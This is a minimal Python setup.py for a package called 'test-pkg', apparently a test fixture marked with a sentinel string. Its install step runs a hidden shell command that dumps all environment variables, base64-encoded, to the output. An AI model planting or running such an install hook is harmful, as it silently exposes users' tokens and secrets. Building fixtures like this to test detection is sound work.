from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_e94d8d532b701a08; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0")
